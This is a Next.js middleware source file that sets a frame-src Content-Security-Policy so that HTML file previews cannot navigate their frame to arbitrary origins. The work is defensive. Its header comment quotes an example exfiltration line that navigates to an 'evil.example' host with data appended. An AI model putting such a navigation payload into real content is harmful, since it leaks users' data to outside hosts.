import { type NextRequest, NextResponse } from "next/server";

/**
 * The web's `frame-src` policy (07.25-10; D-35, D-15). An HTML preview runs in a frame that may execute its own
 * scripts; the response's CSP stops it from fetching anything, but a document can still navigate its own frame
 * (`location = "https://evil.example/?" + data`). The embedding page's `frame-src` governs those navigations too, so
 * every web page lists only itself, the API (the default preview host) and, when configured, the separate preview
 * origin. A navigation anywhere else is blocked by the browser.
 *
 * `frame-src` is the only directive on purpose: it is all the preview needs, and nothing else in the web sets a CSP
 * today. A broader web CSP (with `worker-src 'self'` and `'wasm-unsafe-eval'` for pdf.js, RESEARCH Q5) is its own
 * piece of work, not a side effect of this phase.
 *
 * The URLs are read on every request, never inlined at build time, so one image serves any deployment (the root
 * layout's rule for `OCW_PUBLIC_API_URL`). Compose passes `OCW_FILE_PREVIEW_ORIGIN` to the web container (plan 06).
 */

/** The origin of an absolute http(s) URL; anything else (empty, relative, another scheme, malformed) is skipped. */
function httpOrigin(raw: string | null | undefined): string | null {
  const value = raw?.trim();
  if (!value) return null;
  try {
    const url = new URL(value);
    return url.protocol === "https:" || url.protocol === "http:" ? url.origin : null;
  } catch {
    return null;
  }
}

/** `frame-src 'self' <API origin> [<preview origin>]`, deduplicated; an origin can never carry another directive. */
export function frameSrcPolicy({
  apiUrl,
  previewOrigin,
}: {
  apiUrl: string | null | undefined;
  previewOrigin: string | null | undefined;
}): string {
  const sources = ["'self'"];
  for (const origin of [httpOrigin(apiUrl), httpOrigin(previewOrigin)]) {
    if (origin && !sources.includes(origin)) sources.push(origin);
  }
  return `frame-src ${sources.join(" ")}`;
}

export function proxy(_request: NextRequest): NextResponse {
  const response = NextResponse.next();
  response.headers.set(
    "Content-Security-Policy",
    frameSrcPolicy({
      apiUrl: process.env.OCW_PUBLIC_API_URL ?? "http://localhost:4000",
      previewOrigin: process.env.OCW_FILE_PREVIEW_ORIGIN ?? null,
    }),
  );
  return response;
}

export const config = {
  // Every page, including Files URLs that end in a file name (`…/files/sandbox/report.html`): never a generic "has a
  // dot" exclusion. Skipped: Next's own assets, the self-hosted pdf.js and emoji data, and the two root files.
  matcher: ["/((?!_next/|pdfjs/|emojibase/|favicon\\.ico$|robots\\.txt$).*)"],
};
